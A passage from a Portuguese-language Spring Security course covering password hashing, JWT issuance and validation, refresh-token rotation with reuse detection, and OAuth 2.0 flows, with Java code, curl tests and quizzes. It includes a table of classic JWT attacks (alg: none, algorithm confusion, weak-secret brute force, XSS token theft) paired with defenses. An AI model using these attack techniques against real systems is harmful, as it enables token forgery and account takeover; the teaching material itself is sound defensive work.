custo  8 →   15 ms
custo 10 →   60 ms
custo 12 →  240 ms     ← alvo comum: 100 a 500 ms
custo 14 →  980 ms
```

Cada +1 **dobra** o tempo. Escolha o maior custo que ainda deixe o login confortável, e revise o valor de tempos em tempos.

### Migrando de algoritmo sem invalidar senhas

```java title="src/main/java/br/com/loja/config/SegurancaConfig.java"
@Bean
PasswordEncoder passwordEncoder() {
    Map<String, PasswordEncoder> encoders = new HashMap<>();
    encoders.put("bcrypt", new BCryptPasswordEncoder(12));
    encoders.put("argon2", Argon2PasswordEncoder.defaultsForSpringSecurity_v5_8());

    var delegating = new DelegatingPasswordEncoder("bcrypt", encoders);
    return delegating;
}
```

```text title="como os hashes ficam"
{bcrypt}$2a$12$…
{argon2@SpringSecurity_v5_8}$argon2id$v=19$m=16384,t=2,p=1$…
```

Cada hash carrega o nome do algoritmo. Trocar o padrão não invalida as senhas antigas.

```java title="src/main/java/br/com/loja/usuario/ReHashService.java"
@Service
class ReHashService implements UserDetailsPasswordService {

    private final UsuarioRepository repo;

    @Override
    @Transactional
    public UserDetails updatePassword(UserDetails user, String novoHash) {
        repo.findByEmailIgnoreCase(user.getUsername())
            .ifPresent(u -> u.definirSenha(novoHash));      // o Spring chama isto no login
        return user;
    }
}
```

| Algoritmo | Observação |
| --- | --- |
| **BCrypt** | Maduro, simples, suportado em tudo. Escolha segura |
| **Argon2id** | Vencedor da *Password Hashing Competition*; resiste a GPU por usar memória |
| **scrypt** | Também usa memória; menos comum |
| **PBKDF2** | Exigido por alguns padrões (FIPS); precisa de muitas iterações |

### Política de senha moderna

```java title="src/main/java/br/com/loja/auth/CadastroRequest.java"
@NotBlank
@Size(min = 12, max = 64, message = "use de 12 a 64 caracteres (frases longas são ótimas)")
String senha
```

```text title="diretrizes atuais (NIST)"
✓ tamanho mínimo generoso (12+) e máximo alto (64+)
✓ permitir espaços, símbolos e colar do gerenciador de senhas
✓ bloquear senhas comuns e vazadas
✗ NÃO exigir troca periódica sem motivo
✗ NÃO exigir composição artificial ("1 maiúscula, 1 símbolo…")
✗ NÃO usar perguntas secretas
```

### Verificando senhas vazadas sem enviá-las

```java title="src/main/java/br/com/loja/auth/VazamentoService.java"
@Service
public class VazamentoService {

    private final RestClient client;        // https://api.pwnedpasswords.com

    public boolean jaVazou(String senha) throws NoSuchAlgorithmException {
        String sha1 = HexFormat.of().formatHex(
            MessageDigest.getInstance("SHA-1").digest(senha.getBytes(StandardCharsets.UTF_8)))
            .toUpperCase();

        String prefixo = sha1.substring(0, 5);      // ① só 5 caracteres saem da sua máquina
        String sufixo  = sha1.substring(5);

        String corpo = client.get().uri("/range/{p}", prefixo).retrieve().body(String.class);
        return corpo != null && corpo.lines().anyMatch(l -> l.startsWith(sufixo));
    }
}
```

É o modelo *k-anonymity*: o serviço devolve todos os hashes com aquele prefixo, e a comparação acontece localmente. A senha nunca é enviada.

:::mapa Mapa mental
Hash lento, com salt e custo ajustável: BCrypt ou Argon2id.
`encode` para gravar, `matches` para conferir — nunca `equals`.
Custo medido na sua máquina, mirando 100 a 500 ms.
`DelegatingPasswordEncoder` permite trocar de algoritmo sem invalidar nada.
Tamanho mínimo e lista de vazadas valem mais que regras de composição.
:::

```quiz
P: Por que SHA-256 não serve para guardar senhas?
+ Porque é rápido demais: uma GPU testa bilhões de combinações por segundo
- Porque é reversível
- Porque não aceita salt
- Porque foi quebrado criptograficamente
> Ele é excelente para integridade, que é exatamente o caso em que a velocidade ajuda.

P: Dois hashes BCrypt da mesma senha são diferentes. Como a verificação funciona?
+ O salt está dentro do hash, então `matches` o extrai e recalcula com ele
- O Spring guarda o salt em outra coluna
- O hash é normalizado antes da comparação
- `matches` compara apenas os primeiros caracteres
> É por isso que basta uma coluna no banco e que `equals` nunca funciona.

P: Qual é o efeito de aumentar o custo do BCrypt de 10 para 12?
+ O tempo de cálculo fica cerca de quatro vezes maior
- Dobra o tamanho do hash
- Aumenta o tamanho do salt
- Nenhum efeito prático
> Cada incremento dobra as rodadas, então +2 é quatro vezes mais caro — para você e para o atacante.

P: Para que serve `DelegatingPasswordEncoder`?
+ Permitir trocar de algoritmo no futuro, já que cada hash guarda o nome do algoritmo que o gerou
- Suportar várias senhas por usuário
- Acelerar a verificação
- Criptografar o hash
> Combinado com `UserDetailsPasswordService`, ele ainda re-hasheia a senha no próximo login.
```

---

## 5. JWT: anatomia e emissão

O JWT é o formato de token mais usado em APIs. Antes de usá-lo, é preciso saber exatamente o que ele é — e o que ele **não** é.

### As três partes

```text title="um JWT"
eyJhbGciOiJIUzI1NiJ9 . eyJzdWIiOiIxMiIsInJvbGVzIjpbIkFETUlOIl19 . 3k9fQ2…
└──── header ───────┘   └──────────── payload (claims) ────────┘   └ assinatura ┘
```

```json title="header"
{ "alg": "HS256", "typ": "JWT" }
```

```json title="payload"
{
  "iss": "https://api.loja.com",
  "sub": "12",
  "aud": "app-web",
  "iat": 1797990000,
  "exp": 1797990900,
  "jti": "a3f1c2e4-…",
  "email": "ana@x.com",
  "roles": ["USER"]
}
```

| Claim | Significado |
| --- | --- |
| `sub` | De quem é o token (id do usuário) |
| `iss` | Quem emitiu |
| `aud` | Para quem o token se destina |
| `exp` | Expiração |
| `iat` / `nbf` | Emitido em / válido a partir de |
| `jti` | Identificador único do token |

:::erro JWT assinado **não** é criptografado
Qualquer pessoa decodifica o payload: é apenas Base64. A assinatura garante **integridade** e **autoria**, não sigilo. Nunca coloque senha, CPF, cartão ou qualquer dado sensível ali.
:::

```bash title="terminal — prove você mesmo"
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null; echo
```

### Simétrica ou assimétrica?

| | HS256 (simétrica) | RS256 / ES256 (assimétrica) |
| --- | --- | --- |
| Chave | **Um segredo** compartilhado | **Par**: privada assina, pública verifica |
| Quem valida precisa de | O mesmo segredo (que também **emite**) | Só a chave pública |
| Boa para | Sistema único que emite e valida | **Vários serviços** validando tokens de um emissor |
| Risco | Vazou em um serviço, todos comprometidos | Chave privada fica só no emissor |

### Configuração (HS256, didática)

```yaml title="src/main/resources/application.yml"
app:
  jwt:
    secret: ${JWT_SECRET}            # ≥ 32 bytes, sempre de variável de ambiente
    issuer: https://api.loja.com
    audience: app-web
    access-ttl: PT15M
    refresh-ttl: P7D
```

```java title="src/main/java/br/com/loja/config/JwtConfig.java"
@Configuration
class JwtConfig {

    @Bean
    SecretKey chaveJwt(@Value("${app.jwt.secret}") String segredo) {
        byte[] bytes = segredo.getBytes(StandardCharsets.UTF_8);
        if (bytes.length < 32) throw new IllegalStateException("JWT_SECRET precisa de 32+ bytes");
        return new SecretKeySpec(bytes, "HmacSHA256");
    }

    @Bean
    JwtEncoder jwtEncoder(SecretKey chaveJwt) {
        return new NimbusJwtEncoder(new ImmutableSecret<>(chaveJwt));
    }
}
```

### Emitindo

```java title="src/main/java/br/com/loja/auth/TokenService.java"
@Service
public class TokenService {

    private final JwtEncoder encoder;
    private final JwtProperties props;

    public TokenService(JwtEncoder encoder, JwtProperties props) {
        this.encoder = encoder;
        this.props = props;
    }

    public String emitirAccessToken(UsuarioAutenticado u) {
        Instant agora = Instant.now();

        List<String> papeis = u.getAuthorities().stream()
            .map(GrantedAuthority::getAuthority)
            .filter(a -> a.startsWith("ROLE_"))
            .map(a -> a.substring(5))
            .toList();

        JwtClaimsSet claims = JwtClaimsSet.builder()
            .issuer(props.issuer())
            .audience(List.of(props.audience()))
            .subject(u.getId().toString())                 // ① id, não e-mail: e-mail muda
            .issuedAt(agora)
            .expiresAt(agora.plus(props.accessTtl()))      // ② curto: 15 minutos
            .id(UUID.randomUUID().toString())              // ③ jti, para revogação (aula 7)
            .claim("email", u.getUsername())
            .claim("roles", papeis)
            .claim("tv", u.getTokenVersion())              // ④ versão, para invalidação em massa
            .build();

        JwsHeader header = JwsHeader.with(MacAlgorithm.HS256).build();
        return encoder.encode(JwtEncoderParameters.from(header, claims)).getTokenValue();
    }
}
```

```anotacao
20: o `sub` identifica o usuário de forma estável. E-mail pode ser alterado pelo próprio usuário.
22: TTL curto é a principal defesa de um token que não pode ser revogado individualmente.
23: o jti permite colocar um token específico em uma lista de bloqueio.
26: `tv` comparado com o banco invalida todos os tokens de um usuário de uma vez.
```

### Chaves assimétricas, para vários serviços

```bash title="terminal"
openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:2048
openssl rsa -pubout -in private.pem -out public.pem
```

```java title="src/main/java/br/com/loja/config/JwtRsaConfig.java"
@Configuration
class JwtRsaConfig {

    @Bean
    JWKSource<SecurityContext> jwkSource(RSAPublicKey pub, RSAPrivateKey priv) {
        RSAKey chave = new RSAKey.Builder(pub).privateKey(priv).keyID("principal-2026").build();
        return new ImmutableJWKSet<>(new JWKSet(chave));
    }

    @Bean
    JwtEncoder jwtEncoder(JWKSource<SecurityContext> jwks) { return new NimbusJwtEncoder(jwks); }
}
```

Os serviços que apenas validam recebem só a chave pública — ou a obtêm sozinhos por um endpoint JWKS (aula 6).

### Ataques clássicos

| Ataque | Descrição | Defesa |
| --- | --- | --- |
| `alg: none` | Troca o algoritmo para "nenhum" e remove a assinatura | Bibliotecas modernas rejeitam; **fixe o algoritmo esperado** |
| Confusão RS256 ↔ HS256 | Usa a chave pública como segredo HMAC | Fixe o algoritmo no decoder |
| Segredo fraco | HS256 com segredo curto é quebrado por força bruta | Segredo aleatório de **256 bits ou mais** |
| Sem `exp` | Token vale para sempre | Exija e valide `exp` |
| Dados sensíveis no payload | Qualquer um lê | Só o mínimo necessário |
| Roubo via XSS | Token em `localStorage` | `HttpOnly`, CSP, sanitização |

### Onde guardar no cliente

| Local | Prós | Contras |
| --- | --- | --- |
| `localStorage` | Simples | **Qualquer XSS rouba o token** |
| Cookie `HttpOnly`+`Secure`+`SameSite` | JavaScript não lê | Reabre o risco de CSRF (aula 14) |
| Memória (variável) | Resiste a roubo persistente | Perde ao recarregar a página |

:::dica O padrão mais comum
*Access token* em **memória** e *refresh token* em cookie `HttpOnly` restrito à rota de renovação. Combina o melhor dos dois.
:::

:::mapa Mapa mental
JWT = header + payload + assinatura, tudo legível, nada secreto.
`sub` com id, `exp` curto, `jti` para revogar, `iss`/`aud` para validar.
HS256 para um sistema; RS256 quando outros serviços validam.
Segredo de 32+ bytes, sempre de variável de ambiente.
:::

```quiz
P: Um colega quer colocar o CPF do usuário no payload do JWT para evitar uma consulta. O que responder?
+ Que o payload é legível por qualquer um, então dado pessoal ali é vazamento
- Que funciona, desde que o token seja assinado
- Que funciona, desde que o token seja curto
- Que só é problema se o token for HS256
> Assinatura garante que ninguém **altera** o conteúdo, não que ninguém o **lê**.

P: Por que usar o id do usuário no `sub` em vez do e-mail?
+ Porque o e-mail pode ser alterado, e o `sub` precisa ser estável
- Porque o e-mail deixa o token maior
- Porque o padrão JWT proíbe texto no `sub`
- Porque o id é criptografado
> Tokens emitidos antes da troca de e-mail passariam a apontar para um identificador que não existe mais.

P: Em uma arquitetura com cinco serviços validando tokens de um emissor central, qual algoritmo faz mais sentido?
- HS256, com o segredo compartilhado entre os cinco
+ RS256, porque os serviços só precisam da chave pública
- Nenhum: cada serviço deve emitir o próprio token
- `alg: none`, com validação na borda
> Com HS256, qualquer um dos cinco serviços poderia **emitir** tokens válidos.

P: Qual é a principal defesa contra um token roubado, já que o JWT não pode ser revogado individualmente com facilidade?
+ Tempo de vida curto, combinado com refresh token revogável
- Guardar o token em `localStorage`
- Aumentar o tamanho do segredo
- Usar `alg: none`
> O custo de um token roubado passa a ser de minutos, e não de dias.
```

---

## 6. Resource Server: validando o token em cada requisição

Emitir é metade. Esta aula configura a API para aceitar `Authorization: Bearer`, converter claims em authorities e rejeitar o que não presta.

### A configuração mínima

```xml title="pom.xml"
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
```

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Bean
SecurityFilterChain api(HttpSecurity http, JwtAuthenticationConverter conversor) throws Exception {
    return http
        .securityMatcher("/api/**")
        .csrf(AbstractHttpConfigurer::disable)
        .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(a -> a
            .requestMatchers("/api/auth/**").permitAll()
            .requestMatchers("/api/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .oauth2ResourceServer(o -> o.jwt(j -> j.jwtAuthenticationConverter(conversor)))
        .build();
}
```

### Convertendo claims em authorities

```java title="src/main/java/br/com/loja/config/JwtConversorConfig.java"
@Bean
JwtAuthenticationConverter jwtAuthenticationConverter() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");       // ① nosso claim, não "scope"
    authorities.setAuthorityPrefix("ROLE_");            // ② USER vira ROLE_USER

    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(authorities);
    conversor.setPrincipalClaimName("sub");
    return conversor;
}
```

:::aviso O padrão lê `scope`, com prefixo `SCOPE_`
Se você emitiu `"roles": ["ADMIN"]` e configurou `hasRole("ADMIN")` sem ajustar o conversor, **toda** requisição recebe 403 — e nada no log diz o motivo de forma óbvia.
:::

### Validações além da assinatura

```java title="src/main/java/br/com/loja/config/JwtDecoderConfig.java"
@Bean
JwtDecoder jwtDecoder(SecretKey chaveJwt, JwtProperties props, UsuarioRepository repo) {

    NimbusJwtDecoder decoder = NimbusJwtDecoder.withSecretKey(chaveJwt)
        .macAlgorithm(MacAlgorithm.HS256)                      // ① algoritmo FIXO
        .build();

    OAuth2TokenValidator<Jwt> padrao = JwtValidators.createDefaultWithIssuer(props.issuer());

    OAuth2TokenValidator<Jwt> audiencia = jwt ->
        jwt.getAudience().contains(props.audience())
            ? OAuth2TokenValidatorResult.success()
            : OAuth2TokenValidatorResult.failure(
                new OAuth2Error("invalid_token", "audiência inválida", null));

    OAuth2TokenValidator<Jwt> versao = jwt -> {
        Integer tv = jwt.getClaim("tv");
        Integer atual = repo.tokenVersionDe(Long.valueOf(jwt.getSubject()));
        return Objects.equals(tv, atual)
            ? OAuth2TokenValidatorResult.success()
            : OAuth2TokenValidatorResult.failure(
                new OAuth2Error("invalid_token", "token revogado", null));
    };

    decoder.setJwtValidator(new DelegatingOAuth2TokenValidator<>(padrao, audiencia, versao));
    return decoder;
}
```

```anotacao
5: fixar o algoritmo fecha a porta para a confusão RS256↔HS256 e para `alg: none`.
8: o validador padrão já confere assinatura, `exp`, `nbf` e `iss`.
10-14: `aud` evita que um token emitido para outra API seja aceito aqui.
16-23: a versão do token permite invalidar tudo de um usuário com um único incremento no banco.
```

:::dica O validador de versão consulta o banco
Em volume alto, isso é uma consulta por requisição. Guarde `tokenVersion` em cache (Fase 5, aula 20) com TTL curto, ou aceite a janela de alguns segundos.
:::

### Usando o token no controller

```java title="src/main/java/br/com/loja/usuario/EuController.java"
@GetMapping("/api/eu")
Map<String, Object> eu(@AuthenticationPrincipal Jwt jwt) {
    return Map.of(
        "id", jwt.getSubject(),
        "email", jwt.getClaimAsString("email"),
        "papeis", jwt.getClaimAsStringList("roles"),
        "expiraEm", Objects.requireNonNull(jwt.getExpiresAt()).toString());
}
```

### As respostas de erro

```bash title="terminal"
curl -i localhost:8080/api/eu
# HTTP/1.1 401
# WWW-Authenticate: Bearer

curl -i -H "Authorization: Bearer $TOKEN_EXPIRADO" localhost:8080/api/eu
# HTTP/1.1 401
# WWW-Authenticate: Bearer error="invalid_token", error_description="Jwt expired at …"

curl -i -H "Authorization: Bearer $TOKEN_USER" localhost:8080/api/admin/usuarios
# HTTP/1.1 403
```

### Testando

```java title="src/test/java/br/com/loja/seguranca/ResourceServerTest.java"
@WebMvcTest(PedidoController.class)
class ResourceServerTest {

    @Autowired MockMvc mvc;

    @Test
    void semTokenDa401() throws Exception {
        mvc.perform(get("/api/pedidos")).andExpect(status().isUnauthorized());
    }

    @Test
    void comJwtDeUsuarioComum() throws Exception {
        mvc.perform(get("/api/pedidos")
                .with(jwt().jwt(j -> j.subject("42").claim("roles", List.of("USER")))
                           .authorities(new SimpleGrantedAuthority("ROLE_USER"))))
           .andExpect(status().isOk());
    }

    @Test
    void usuarioComumNaoEntraNoAdmin() throws Exception {
        mvc.perform(get("/api/admin/usuarios")
                .with(jwt().authorities(new SimpleGrantedAuthority("ROLE_USER"))))
           .andExpect(status().isForbidden());
    }

    @Test
    void tokenAdulteradoDa401() throws Exception {
        mvc.perform(get("/api/pedidos").header("Authorization", "Bearer abc.def.ghi"))
           .andExpect(status().isUnauthorized());
    }
}
```

:::mapa Mapa mental
`oauth2ResourceServer().jwt()` instala o filtro que lê `Authorization: Bearer`.
O conversor traduz claims em authorities — e o padrão (`scope`/`SCOPE_`) raramente é o que você emitiu.
Valide **sempre** assinatura, `exp`, `iss` e `aud`, com o algoritmo fixo.
Revogação em massa por versão de token; revogação individual por `jti`.
:::

```quiz
P: Você emite `"roles": ["ADMIN"]` e usa `hasRole("ADMIN")`, mas recebe 403. Qual é a causa mais provável?
+ O conversor padrão lê o claim `scope` com prefixo `SCOPE_`, e não o seu claim `roles`
- O token expirou
- Falta `@EnableMethodSecurity`
- O algoritmo está errado
> É preciso ajustar `setAuthoritiesClaimName` e `setAuthorityPrefix`.

P: Por que fixar o algoritmo no decoder?
+ Para impedir ataques que trocam o algoritmo do token, como `alg: none` ou confusão RS256/HS256
- Para acelerar a validação
- Porque o Nimbus exige
- Para reduzir o tamanho do token
> O atacante controla o header do token; o servidor não pode confiar nele para decidir como validar.

P: Para que serve validar o claim `aud`?
+ Para recusar um token legítimo emitido para **outra** API do mesmo emissor
- Para identificar o usuário
- Para medir a expiração
- Para escolher o algoritmo
> Sem isso, um token do app mobile valeria no painel administrativo, por exemplo.

P: Qual é a diferença entre revogar por `jti` e por versão de token?
+ `jti` invalida um token específico; a versão invalida todos os tokens daquele usuário de uma vez
- Não há diferença
- `jti` só funciona com RS256
- A versão exige Redis
> Na prática, usa-se a versão na troca de senha e o `jti` para derrubar uma sessão específica.
```

---

## 7. Refresh tokens, rotação e revogação

Token de acesso curto protege contra roubo, mas obrigaria login a cada 15 minutos. O refresh token resolve isso — se for implementado com rotação e detecção de reuso.

### Os dois tokens

| | Access token | Refresh token |
| --- | --- | --- |
| Vida | Curta (minutos) | Longa (dias) |
| Enviado para | **Toda** requisição | **Só** o endpoint de renovação |
| Formato | JWT, validado sem banco | Opaco (aleatório), guardado no banco |
| Revogação | Difícil | **Fácil**: apaga do banco |

:::fluxo O ciclo
Login | access + refresh
API | usa o access
401 | access expirou
Refresh | troca por um novo par
Rotação | o refresh antigo morre
:::

### A tabela

```sql title="src/main/resources/db/migration/V21__refresh_token.sql"
create table refresh_token (
  id         bigint      generated always as identity primary key,
  usuario_id bigint      not null references usuario(id) on delete cascade,
  token_hash varchar(64) not null unique,          -- SHA-256; nunca o token em claro
  familia    uuid        not null,                 -- detecta reuso em cadeia
  expira_em  timestamptz not null,
  usado      boolean     not null default false,
  criado_em  timestamptz not null default now()
);

create index idx_refresh_familia on refresh_token (familia);
create index idx_refresh_usuario on refresh_token (usuario_id);
```

:::definicao Família de tokens
Todos os refresh tokens descendentes de um mesmo login compartilham um identificador de família. Isso permite, ao detectar reuso, invalidar **toda a linhagem** — e não apenas o token repetido.
:::

### Gerando com segurança

```java title="src/main/java/br/com/loja/auth/TokenOpaco.java"
public final class TokenOpaco {

    private static final SecureRandom RANDOM = new SecureRandom();   // ① nunca java.util.Random

    private TokenOpaco() {}

    public static String gerar() {
        byte[] bytes = new byte[32];                                  // ② 256 bits de entropia
        RANDOM.nextBytes(bytes);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
    }

    public static String hash(String token) {
        try {
            return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
                .digest(token.getBytes(StandardCharsets.UTF_8)));     // ③ só o hash vai ao banco
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);
        }
    }
}
```

```anotacao
3: `java.util.Random` é previsível: dada uma sequência, dá para prever a próxima. SecureRandom, não.
8: 32 bytes aleatórios tornam a adivinhação inviável.
13-14: como o token é aleatório e de alta entropia, SHA-256 basta — BCrypt seria desnecessário e lento aqui.
```

### Emissão do par

```java title="src/main/java/br/com/loja/auth/TokenService.java"
@Transactional
public TokenResposta emitirPar(UsuarioAutenticado u, UUID familia) {
    String access  = emitirAccessToken(u);
    String refresh = TokenOpaco.gerar();

    refreshRepo.save(new RefreshToken(
        u.getId(),
        TokenOpaco.hash(refresh),
        familia != null ? familia : UUID.randomUUID(),
        Instant.now().plus(props.refreshTtl())));

    return new TokenResposta(access, refresh, "Bearer", props.accessTtl().toSeconds());
}
```

### Renovação com detecção de reuso

```java title="src/main/java/br/com/loja/auth/RefreshService.java"
@Service
public class RefreshService {

    private static final Logger log = LoggerFactory.getLogger(RefreshService.class);

    private final RefreshTokenRepository repo;
    private final UsuarioDetailsService usuarios;
    private final TokenService tokens;

    @Transactional
    public TokenResposta renovar(String refreshBruto) {
        RefreshToken token = repo.findByTokenHash(TokenOpaco.hash(refreshBruto))
            .orElseThrow(() -> new BadCredentialsException("Refresh token inválido"));

        if (token.isUsado()) {                                  // ① já rotacionado: roubo provável
            repo.revogarFamilia(token.getFamilia());
            log.warn("reuso de refresh token detectado usuario={} familia={}",
                     token.getUsuarioId(), token.getFamilia());
            throw new BadCredentialsException("Sessão encerrada por segurança");
        }
        if (token.getExpiraEm().isBefore(Instant.now())) {
            throw new BadCredentialsException("Refresh token expirado");
        }

        token.marcarUsado();                                    // ② rotação
        var u = usuarios.carregarPorId(token.getUsuarioId());
        return tokens.emitirPar(u, token.getFamilia());         // ③ mesma família
    }
}
```

```java title="src/main/java/br/com/loja/auth/RefreshTokenRepository.java"
@Modifying
@Query("update RefreshToken r set r.usado = true where r.familia = :familia")
int revogarFamilia(@Param("familia") UUID familia);

@Modifying
@Query("update RefreshToken r set r.usado = true where r.usuarioId = :id")
int revogarTodosDoUsuario(@Param("id") Long usuarioId);
```

:::bastidor Por que o reuso indica roubo
Com rotação, cada refresh token é usado **uma vez**. Se o mesmo token aparece duas vezes, ou o cliente legítimo repetiu uma requisição, ou alguém copiou o token. Como não dá para distinguir, a resposta segura é derrubar a família inteira e obrigar um login novo.
:::

### Logout

```java title="src/main/java/br/com/loja/auth/AuthController.java"
@PostMapping("/logout")
@ResponseStatus(HttpStatus.NO_CONTENT)
void logout(@RequestBody RefreshRequest req) {
    refreshService.revogar(req.refreshToken());
}

@PostMapping("/logout-todos")
@ResponseStatus(HttpStatus.NO_CONTENT)
void logoutDeTudo(@AuthenticationPrincipal UsuarioAutenticado u) {
    refreshService.revogarTodosDoUsuario(u.getId());
}
```

### Entregando o refresh em cookie

```java title="src/main/java/br/com/loja/auth/AuthController.java"
@PostMapping("/login")
ResponseEntity<AccessResposta> login(@Valid @RequestBody LoginRequest req) {
    var par = service.autenticar(req);

    ResponseCookie cookie = ResponseCookie.from("refresh", par.refreshToken())
        .httpOnly(true)                       // ① JavaScript não lê
        .secure(true)                         // ② só por HTTPS
        .sameSite("Strict")                   // ③ não vai em requisição de outro site
        .path("/api/auth/refresh")            // ④ só nessa rota
        .maxAge(Duration.ofDays(7))
        .build();

    return ResponseEntity.ok()
        .header(HttpHeaders.SET_COOKIE, cookie.toString())
        .body(new AccessResposta(par.accessToken(), "Bearer", par.expiresIn()));
}
```

### Revogação individual por `jti`

```java title="src/main/java/br/com/loja/auth/RevogacaoService.java"
@Service
public class RevogacaoService {

    private final StringRedisTemplate redis;

    public void revogar(Jwt jwt) {
        Duration restante = Duration.between(Instant.now(), Objects.requireNonNull(jwt.getExpiresAt()));
        if (!restante.isNegative()) {
            redis.opsForValue().set("jwt:bloqueado:" + jwt.getId(), "1", restante);  // TTL = vida restante
        }
    }

    public boolean estaRevogado(String jti) {
        return Boolean.TRUE.equals(redis.hasKey("jwt:bloqueado:" + jti));
    }
}
```

A lista de bloqueio só precisa guardar o token até a expiração natural — depois disso, ele já não vale.

### Testando o ciclo

```bash title="terminal"
R1=$(curl -s -X POST localhost:8080/api/auth/login -H 'Content-Type: application/json' \
     -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | jq -r .refreshToken)

R2=$(curl -s -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}" | jq -r .refreshToken)        # ok

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R1\"}"                                # 401: reuso detectado

curl -i -X POST localhost:8080/api/auth/refresh -H 'Content-Type: application/json' \
     -d "{\"refreshToken\":\"$R2\"}"                                # 401 TAMBÉM: família derrubada
```

:::mapa Mapa mental
Access curto e sem estado; refresh longo, opaco e guardado — como **hash**.
Rotação a cada uso; reuso derruba a família inteira.
Trocar a senha revoga tudo (versão de token + refresh tokens).
Refresh em cookie `HttpOnly` com `path` restrito reduz a superfície.
:::

```quiz
P: Por que guardar apenas o hash do refresh token no banco?
+ Porque, se o banco vazar, os tokens roubados não podem ser usados
- Para economizar espaço
- Porque o token é longo demais para a coluna
- Porque o Spring exige
> É o mesmo raciocínio das senhas, com um detalhe: como o token é aleatório e longo, SHA-256 basta.

P: O que significa o mesmo refresh token ser apresentado duas vezes?
+ Que ele foi reusado, o que indica cópia: a resposta segura é invalidar toda a família
- Que o cliente está funcionando corretamente
- Que a rotação falhou
- Que o token expirou
> Não dá para distinguir cliente distraído de atacante, então assume-se o pior.

P: Por que o cookie do refresh usa `path=/api/auth/refresh`?
+ Para o navegador só enviá-lo nessa rota, reduzindo a exposição
- Para melhorar o desempenho
- Porque cookies exigem um path
- Para permitir CORS
> Um cookie com `path=/` acompanharia todas as requisições, inclusive as que não precisam dele.

P: Até quando um `jti` precisa ficar na lista de bloqueio?
+ Até a expiração natural daquele token
- Para sempre
- Por 24 horas
- Até o próximo login
> Depois do `exp`, o token já é inválido por conta própria, e a entrada só ocuparia memória.
```

---

## 8. OAuth 2.0: papéis, fluxos e quando usar

OAuth 2.0 é um protocolo de **autorização delegada**: deixa uma aplicação acessar recursos em nome do usuário, sem receber a senha dele.

:::analogia Analogia — a chave do manobrista
Você entrega ao manobrista uma chave que só liga o carro e abre a porta, não o porta-malas, e que expira em duas horas. Não é a sua chave: é um **token** com escopo e prazo. OAuth faz isso com acesso a dados.
:::

:::definicao OAuth não é autenticação
Ele responde "este aplicativo pode acessar tal recurso?". Saber **quem** é o usuário é papel do OpenID Connect, construído em cima dele (aula 10).
:::

### Os quatro papéis

| Papel | Quem é | Exemplo |
| --- | --- | --- |
| **Resource Owner** | O dono dos dados | O usuário |
| **Client** | A aplicação que quer acesso | Seu app web, mobile ou back-end |
| **Authorization Server** | Autentica o usuário e **emite tokens** | Keycloak, Google, Auth0 |
| **Resource Server** | Guarda os dados e valida tokens | A sua API (aula 6) |

### Os fluxos

| Fluxo | Quando usar | Situação |
| --- | --- | --- |
| **Authorization Code + PKCE** | App web, SPA e mobile, com usuário | **O padrão atual** |
| **Client Credentials** | Serviço chamando serviço | Sem usuário |
| **Refresh Token** | Renovar o access token | Complementar |
| ~~Implicit~~ | — | **Obsoleto**: token exposto na URL |
| ~~Password (ROPC)~~ | — | **Obsoleto**: o cliente recebe a senha |

### Client Credentials, ponta a ponta

```bash title="terminal"
curl -s -X POST http://localhost:8081/realms/loja/protocol/openid-connect/token \
  -d grant_type=client_credentials \
  -d client_id=servico-relatorios \
  -d client_secret=$RELATORIOS_SECRET | jq -r .access_token
```

```yaml title="src/main/resources/application.yml"
spring:
  security:
    oauth2:
      client:
        registration:
          relatorios:
            client-id: servico-relatorios
            client-secret: ${RELATORIOS_SECRET}
            authorization-grant-type: client_credentials
            scope: relatorios:ler
        provider:
          relatorios:
            token-uri: http://localhost:8081/realms/loja/protocol/openid-connect/token
```

```java title="src/main/java/br/com/loja/config/ClientCredentialsConfig.java"
@Bean
OAuth2AuthorizedClientManager clientManager(ClientRegistrationRepository registros,
                                            OAuth2AuthorizedClientService servico) {
    var provider = OAuth2AuthorizedClientProviderBuilder.builder()
        .clientCredentials()
        .refreshToken()
        .build();

    var manager = new AuthorizedClientServiceOAuth2AuthorizedClientManager(registros, servico);
    manager.setAuthorizedClientProvider(provider);
    return manager;
}
```

O Spring obtém, guarda e renova o token sozinho. O seu código só faz a chamada HTTP.

### Scopes na API

```yaml title="src/main/resources/application.yml"
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: http://localhost:8081/realms/loja      # descoberta automática + JWKS
```

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
http.authorizeHttpRequests(a -> a
        .requestMatchers(HttpMethod.GET,    "/api/pedidos/**").hasAuthority("SCOPE_pedidos:ler")
        .requestMatchers(HttpMethod.POST,   "/api/pedidos/**").hasAuthority("SCOPE_pedidos:escrever")
        .requestMatchers(HttpMethod.DELETE, "/api/pedidos/**").hasAuthority("SCOPE_pedidos:admin")
        .anyRequest().authenticated())
    .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
```

:::dica `issuer-uri` faz muito trabalho
Com ele, o Spring baixa `/.well-known/openid-configuration`, descobre o endereço do JWKS, busca as chaves públicas e passa a validar assinatura, `iss` e `exp` sem você escrever um decoder.
:::

### Keycloak local, para praticar

```yaml title="docker-compose.yml"
services:
  keycloak:
    image: quay.io/keycloak/keycloak:latest
    command: ["start-dev", "--http-port=8081"]
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
    ports: ["8081:8081"]
```

```bash title="terminal"
curl -s http://localhost:8081/realms/loja/.well-known/openid-configuration \
  | jq '.authorization_endpoint, .token_endpoint, .jwks_uri'
```

